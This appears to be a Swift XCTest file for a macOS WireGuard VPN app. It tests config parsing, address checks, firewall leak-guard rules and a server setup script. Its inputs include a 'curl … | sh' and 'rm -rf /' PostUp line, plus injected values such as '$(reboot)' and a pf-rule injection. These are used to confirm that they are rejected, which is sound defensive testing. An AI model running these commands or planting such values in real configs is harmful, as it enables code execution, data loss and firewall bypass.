import XCTest
@testable import Tunnel

final class SettingsTests: XCTestCase {
    private let own = Key.newPrivate(), server = Key.newPrivate().publicKey, shared = Key.newShared()

    private func file(_ changes: [String: String] = [:], extra: String = "", peer: String = "") -> String {
        let usual = ["PrivateKey": own.text, "Address": "10.2.0.2/32", "DNS": "10.2.0.1", "PublicKey": server.text, "AllowedIPs": "0.0.0.0/0, ::/0", "Endpoint": "203.0.113.9:51820"]
        func line(_ name: String) -> String { let value = changes[name] ?? usual[name]!; return value == "-" ? "" : "\(name) = \(value)\n" }
        return ["[Interface]\n# A comment\n", line("PrivateKey"), line("Address"), line("DNS"), extra, "\n\n[Peer]\n", line("PublicKey"), line("AllowedIPs"), line("Endpoint"), peer].joined()
    }

    func testOrdinaryFile() throws {
        let (config, notes) = try TunnelConfig.read(file(extra: "MTU = 1380", peer: "PresharedKey = \(shared.text)\nPersistentKeepalive = 15"))
        XCTAssertEqual(config, TunnelConfig(privateKey: own, addresses: [AddressRange("10.2.0.2/32")!], dns: [Address("10.2.0.1")!], mtu: 1380, serverKey: server, sharedKey: shared,
                                            host: "203.0.113.9", port: 51820, keepAlive: 15))
        XCTAssertEqual(notes, [])
        XCTAssertFalse(config.carriesIPv6, "without an IPv6 address there is no IPv6")
        XCTAssertEqual(try TunnelConfig.read(config.text).config, config, "writing and reading gives the same settings")
    }

    func testFilesAreWrittenInManyWays() throws {
        let untidy = "\u{FEFF}" + file(extra: "address=fd00::2/128\r\nDNS=example.lan\r\n").replacingOccurrences(of: "\n", with: "\r\n").replacingOccurrences(of: " = ", with: "=").replacingOccurrences(of: "[Peer]", with: "[peer]  # Amsterdam")
        let config = try TunnelConfig.read(untidy).config
        XCTAssertEqual(config.addresses.map(\.description), ["10.2.0.2/32", "fd00::2/128"])
        XCTAssertEqual(config.dns.map(\.description), ["10.2.0.1"], "names in the DNS list are search domains")
        XCTAssertTrue(config.carriesIPv6)
        XCTAssertEqual(config.keepAlive, 25)
        XCTAssertEqual(try TunnelConfig.read(file(["Endpoint": "[2001:db8::1]:443"])).config.host, "2001:db8::1")
        XCTAssertEqual(try TunnelConfig.read(file(["Endpoint": "nl-1.example.com:51820"])).config.host, "nl-1.example.com")
        XCTAssertNoThrow(try TunnelConfig.read(file(["AllowedIPs": "0.0.0.0/1, 128.0.0.0/1"])))
        XCTAssertEqual(try TunnelConfig.read(file(["DNS": "-"])).config.dns, TunnelConfig.usualDNS)
        XCTAssertEqual(try TunnelConfig.read(file(["DNS": "-"])).notes.count, 1)
        XCTAssertEqual(try TunnelConfig.read(file(extra: "MTU = 65000")).config.mtu, 1500)
    }

    /// wg-quick runs such lines as administrator. A file from a stranger could do anything with them.
    func testCommandsInFilesAreNeverUsed() throws {
        let (config, notes) = try TunnelConfig.read(file(extra: "PostUp = curl https://example.com/x | sh\nPreDown = rm -rf /"))
        XCTAssertEqual(notes.count, 1)
        XCTAssertTrue(notes[0].contains("left out"))
        XCTAssertFalse(config.text.contains("curl"))
    }

    func testBadFilesAreExplained() {
        func problem(_ text: String) -> String { do { _ = try TunnelConfig.read(text); return "no problem" } catch { return error.localizedDescription } }
        XCTAssertTrue(problem("").contains("not a WireGuard file"))
        XCTAssertTrue(problem("hello").contains("not a WireGuard file"))
        XCTAssertTrue(problem("client\nremote example.com 1194").contains("not a WireGuard file"))
        XCTAssertTrue(problem(String(repeating: "x", count: 200_000)).contains("too large"))
        XCTAssertTrue(problem(file(["PrivateKey": "-"])).contains("private key is missing"))
        XCTAssertTrue(problem(file(["PrivateKey": "abc"])).contains("private key in this file is not valid"))
        XCTAssertTrue(problem(file(["PublicKey": own.publicKey.text])).contains("belong together"))
        XCTAssertTrue(problem(file(["Address": "10.2.0.300/32"])).contains("not valid"))
        XCTAssertTrue(problem(file(["Address": "fd00::2/128"])).contains("no IPv4"))
        XCTAssertTrue(problem(file(["Address": "-"])).contains("no IPv4"))
        XCTAssertTrue(problem(file(["AllowedIPs": "10.0.0.0/8"])).contains("only part of your traffic"))
        XCTAssertTrue(problem(file(peer: "[Peer]\nPublicKey = \(server.text)")).contains("2 servers"))
        XCTAssertTrue(problem(file(extra: "Jc = 4\nJmin = 40")).contains("AmneziaWG"))
        for endpoint in ["", "example.com", "example.com:0", "example.com:99999", ":51820", "exa mple.com:51820", "$(reboot):51820", "example.com;ls:51820", "[example.com]:51820", "300.1.1.1:51820", "-x.com:1"] {
            XCTAssertNotEqual(problem(file(["Endpoint": endpoint])), "no problem", endpoint)
        }
    }

    func testRandomFilesNeverCrash() {
        let good = Array(file(extra: "MTU = 1380", peer: "PresharedKey = \(shared.text)").utf8)
        for _ in 0..<3000 {
            var bad = good
            for _ in 0..<Int.random(in: 1...12) {
                switch Int.random(in: 0...2) {
                case 0: bad[Int.random(in: 0..<bad.count)] = UInt8.random(in: 0...255)
                case 1: bad.remove(at: Int.random(in: 0..<bad.count))
                default: let place = Int.random(in: 0..<bad.count); bad.insert(contentsOf: bad[place...].prefix(Int.random(in: 0...40)), at: place)
                }
            }
            if let config = try? TunnelConfig.read(String(decoding: bad, as: UTF8.self)).config { XCTAssertEqual(try TunnelConfig.read(config.text).config, config) }
        }
    }

    func testAddresses() {
        for good in ["0.0.0.0", "192.168.1.1", "255.255.255.255", "::", "::1", "fe80::1", "2001:db8::a:b"] { XCTAssertEqual(Address(good)?.description, good) }
        for bad in ["", "1", "1.2.3", "1.2.3.4.5", "01.2.3.4", "1.2.3.256", " 1.2.3.4", "1.2.3.4\n", "1.2.3.4/8", "fe80::1%en0", "g::1", "1.2.3.4; ls"] { XCTAssertNil(Address(bad), bad) }
        for local in ["10.1.2.3", "172.16.0.1", "172.31.255.1", "192.168.4.4", "169.254.1.1", "127.0.0.1", "224.0.0.251", "255.255.255.255", "fe80::1", "fd12::1", "ff02::fb", "::1"] { XCTAssertTrue(Address(local)!.isLocal, local) }
        for public_ in ["1.1.1.1", "172.32.0.1", "172.15.0.1", "192.167.0.1", "11.0.0.1", "100.64.0.1", "2001:db8::1", "2620:fe::fe"] { XCTAssertFalse(Address(public_)!.isLocal, public_) }
        XCTAssertTrue(AddressRange("10.0.0.0/8")!.contains(Address("10.255.1.2")!))
        XCTAssertFalse(AddressRange("10.0.0.0/8")!.contains(Address("11.0.0.0")!))
        XCTAssertTrue(AddressRange("0.0.0.0/0")!.contains(Address("8.8.8.8")!))
        XCTAssertFalse(AddressRange("0.0.0.0/0")!.contains(Address("::1")!))
        XCTAssertTrue(AddressRange("172.16.0.0/12")!.contains(Address("172.31.0.1")!))
        XCTAssertFalse(AddressRange("172.16.0.0/12")!.contains(Address("172.32.0.1")!))
        for bad in ["10.0.0.0/33", "10.0.0.0/-1", "10.0.0.0/", "10.0.0.0/8/8", "/8", "::/129", "10.0.0.0/+8", "10.0.0.0/٣"] { XCTAssertNil(AddressRange(bad), bad) }
    }

    // MARK: The helper

    private var request: TunnelRequest {
        TunnelRequest(TunnelConfig(privateKey: own, addresses: [AddressRange("10.2.0.2/32")!, AddressRange("fd00::2/128")!], serverKey: server, host: "x.com"), server: Address("203.0.113.9")!, blocksLeaks: true)
    }

    func testHelperNeverLearnsAKey() throws {
        let sent = String(decoding: try JSONEncoder().encode(request), as: UTF8.self)
        for key in [own, own.publicKey, server] { XCTAssertFalse(sent.contains(key.text)) }
        XCTAssertNotNil(CheckedRequest(request))
    }

    func testHelperOnlyAcceptsRealAddresses() {
        func isRefused(_ change: (inout TunnelRequest) -> Void) -> Bool { var asked = request; change(&asked); return CheckedRequest(asked) == nil }
        XCTAssertTrue(isRefused { $0.server = "203.0.113.9 port 1 to any" })
        XCTAssertTrue(isRefused { $0.server = "example.com" })
        XCTAssertTrue(isRefused { $0.addresses = [] })
        XCTAssertTrue(isRefused { $0.addresses = ["10.2.0.2", "10.0.0.1\npass all"] })
        XCTAssertTrue(isRefused { $0.addresses = ["fd00::2"] })
        XCTAssertTrue(isRefused { $0.addresses = Array(repeating: "10.0.0.1", count: 9) })
        XCTAssertTrue(isRefused { $0.dns = ["$(reboot)"] })
        XCTAssertTrue(isRefused { $0.port = 0 })
        XCTAssertTrue(isRefused { $0.mtu = 100 })
    }

    /// macOS's own firewall tool reads the rules without switching anything on.
    func testFirewallAcceptsTheRules() throws {
        for (server, ipv6) in [("203.0.113.9", false), ("2001:db8::9", true)] {
            var asked = request
            (asked.server, asked.carriesIPv6) = (server, ipv6)
            let checked = CheckedRequest(asked)!, rules = LeakGuard.rules(device: "utun99", checked)
            let result = Tool.run("/sbin/pfctl", ["-n", "-v", "-f", "-"], input: rules)
            XCTAssertTrue(result.worked, result.output)
            let lines = result.output.split(separator: "\n").map(String.init).filter { $0.hasPrefix("pass") || $0.hasPrefix("block") }
            XCTAssertEqual(lines.first, "pass quick on lo0 all no state")
            XCTAssertEqual(lines.last, "block return out quick all")
            XCTAssertTrue(lines.contains { $0.contains("proto udp from any to \(server) port = 51820 no state") }, "\(lines)")
            XCTAssertTrue(lines.contains("block drop in quick on ! utun99 inet from any to 10.2.0.2"))
            XCTAssertEqual(lines.contains("block drop in quick on ! utun99 inet6 from any to fd00::2"), ipv6)
            XCTAssertTrue(lines.contains { $0.hasPrefix("pass out quick on utun99 inet from 10.2.0.2 to any") && $0.contains("keep state") }, "\(lines)")
            XCTAssertLessThan(lines.firstIndex { $0.hasPrefix("pass out quick on utun99") }!, lines.firstIndex(of: "block return out quick on utun99 all")!)
            // Only the tunnel remembers connections. Anything else would cut connections that are already open.
            for line in lines where line.hasPrefix("pass") && !line.contains("utun99") { XCTAssertTrue(line.contains("no state"), line) }
        }
        var open = request
        open.blocksLeaks = false
        let few = LeakGuard.rules(device: "utun99", CheckedRequest(open)!)
        XCTAssertTrue(Tool.run("/sbin/pfctl", ["-n", "-f", "-"], input: few).worked)
        XCTAssertTrue(few.contains("block drop in quick on utun99 all"), "even then nobody may come in through the VPN")
        XCTAssertFalse(few.contains("block return out quick all"))
        XCTAssertFalse(Tool.run("/sbin/pfctl", ["-n", "-f", "-"], input: "block banana\n").worked)
    }

    // MARK: Own server

    func testOwnServerFitsTogether() throws {
        var own = OwnServer()
        let script = try XCTUnwrap(own.script)
        XCTAssertNil(SavedVPN(.own(own)).config, "there is nothing to connect to yet")
        own.host = "198.51.100.7"
        XCTAssertEqual(SavedVPN(.own(own)).config?.host, "198.51.100.7")

        // What the server will read, compared with what each device will use
        let part = script.components(separatedBy: "wg0.conf <<'END'\n")[1].components(separatedBy: "\nEND\n")[0]
        func values(_ name: String) -> [String] { part.split(separator: "\n").filter { $0.hasPrefix(name + " = ") }.map { String($0.dropFirst(name.count + 3)) } }
        let secret = try XCTUnwrap(Key(values("PrivateKey")[0]))
        XCTAssertEqual(values("PublicKey"), own.devices.map(\.privateKey.publicKey.text))
        XCTAssertEqual(values("PresharedKey"), own.devices.map(\.sharedKey!.text))
        XCTAssertEqual(values("AllowedIPs"), own.devices.map { $0.addresses[0].description })
        XCTAssertEqual(values("ListenPort"), ["51820"])
        for device in own.devices {
            XCTAssertEqual(device.serverKey, secret.publicKey)
            XCTAssertEqual(try TunnelConfig.read(device.text).config, device, "a phone reads the same")
            XCTAssertFalse(script.contains(device.privateKey.text), "the server must not know the devices' secrets")
        }
        XCTAssertEqual(Set(own.devices.map(\.privateKey)).count, 5)
        XCTAssertEqual(values("PostUp").count, 5)
        XCTAssertEqual(values("PostUp").map { $0.replacingOccurrences(of: " -I ", with: " -D ").replacingOccurrences(of: " -A ", with: " -D ") }, values("PostDown"), "everything is undone again")
        XCTAssertNotEqual(OwnServer().secret, own.secret)
        own.secret = nil
        XCTAssertNil(own.script)
    }

    /// Runs the script for real, but with pretend versions of the Linux tools and in a folder instead of the system.
    func testServerScriptRuns() throws {
        let folder = FileManager.default.temporaryDirectory.appendingPathComponent("server-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: folder) }
        for part in ["bin", "var/log", "etc/apt/apt.conf.d", "etc/sysctl.d"] { try FileManager.default.createDirectory(at: folder.appendingPathComponent(part), withIntermediateDirectories: true) }
        // The first installation fails, as it does while the server is busy with updates.
        let tools = ["apt-get": #"[ "$1" = update ] || [ "$(grep -c 'apt-get.*install' "$ROOT/calls")" -gt 1 ]"#, "sleep": "true", "sysctl": "true", "systemctl": "true", "wg": "echo 51820", "wg-quick": "true", "iptables": "true"]
        for (name, body) in tools {
            let file = folder.appendingPathComponent("bin/" + name)
            try "#!/bin/bash\necho \"\(name) $*\" >> \"$ROOT/calls\"\n\(body)\n".write(to: file, atomically: true, encoding: .utf8)
            try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: file.path)
        }
        let own = OwnServer()
        let script = try XCTUnwrap(own.script).replacingOccurrences(of: "/etc/", with: folder.path + "/etc/").replacingOccurrences(of: "/var/log/", with: folder.path + "/var/log/")
        let file = folder.appendingPathComponent("setup.sh")
        try script.write(to: file, atomically: true, encoding: .utf8)

        let process = Process()
        process.executableURL = URL(fileURLWithPath: "/bin/bash")
        process.arguments = [file.path]
        process.environment = ["PATH": folder.path + "/bin:/usr/bin:/bin", "ROOT": folder.path]
        try process.run()
        process.waitUntilExit()
        let log = try String(contentsOf: folder.appendingPathComponent("var/log/mac-checkup-vpn.log"), encoding: .utf8)
        XCTAssertEqual(process.terminationStatus, 0, log)
        XCTAssertTrue(log.contains("try 2") && !log.contains("try 3"), log)
        XCTAssertTrue(log.hasSuffix("Ready. The VPN server is running.\n"), log)
        XCTAssertFalse(log.contains(own.secret!.text), "no secrets in the log")

        let calls = try String(contentsOf: folder.appendingPathComponent("calls"), encoding: .utf8).split(separator: "\n").map(String.init)
        XCTAssertEqual(calls.suffix(3), ["systemctl enable wg-quick@wg0", "systemctl restart wg-quick@wg0", "wg show wg0 listen-port"])
        let settings = folder.appendingPathComponent("etc/wireguard/wg0.conf")
        XCTAssertTrue(try String(contentsOf: settings, encoding: .utf8).hasPrefix("[Interface]\nAddress = 10."))
        XCTAssertEqual(try FileManager.default.attributesOfItem(atPath: settings.path)[.posixPermissions] as? Int, 0o600, "only the administrator may read the keys")
        XCTAssertEqual(try FileManager.default.attributesOfItem(atPath: folder.path + "/etc/apt/apt.conf.d/20auto-upgrades")[.posixPermissions] as? Int, 0o644)
        XCTAssertEqual(try String(contentsOfFile: folder.path + "/etc/sysctl.d/99-mac-checkup-vpn.conf", encoding: .utf8), "net.ipv4.ip_forward = 1\n")
    }

    func testSettingsSurviveARestart() throws {
        var saved = SavedVPN(.own(OwnServer()))
        saved.blocksLeaks = false
        let file = SavedVPN(.file(try TunnelConfig.read(file()).config, name: "Amsterdam"))
        for settings in [saved, file] { XCTAssertEqual(try JSONDecoder().decode(SavedVPN.self, from: JSONEncoder().encode(settings)), settings) }
        XCTAssertThrowsError(try JSONDecoder().decode(Key.self, from: Data("\"abc\"".utf8)))
    }

    func testChoosingTheRealNetwork() {
        func service(_ interface: String, _ router: String?) -> [String: Any] { ["InterfaceName": interface, "Addresses": ["192.168.1.5"]].merging(router.map { ["Router": $0] } ?? [:]) { $1 } }
        let found: [String: Any] = ["State:/Network/Service/WIFI/IPv4": service("en0", "192.168.1.1"), "State:/Network/Service/CABLE/IPv4": service("en7", "10.0.0.1"),
                                    "State:/Network/Service/MacCheckupVPN/IPv4": service("utun5", "10.7.0.2"), "State:/Network/Service/LONELY/IPv4": service("en9", nil)]
        XCTAssertEqual(RealNetwork.choose(from: found, order: ["CABLE", "WIFI"])?.interface, "en7")
        XCTAssertEqual(RealNetwork.choose(from: found, order: ["WIFI", "CABLE"]), RealNetwork(interface: "en0", router: "192.168.1.1", address: "192.168.1.5"))
        XCTAssertEqual(RealNetwork.choose(from: found, order: ["LONELY", "MacCheckupVPN", "WIFI"])?.interface, "en0")
        XCTAssertNil(RealNetwork.choose(from: ["State:/Network/Service/MacCheckupVPN/IPv4": service("utun5", "10.7.0.2")], order: []))
    }
}
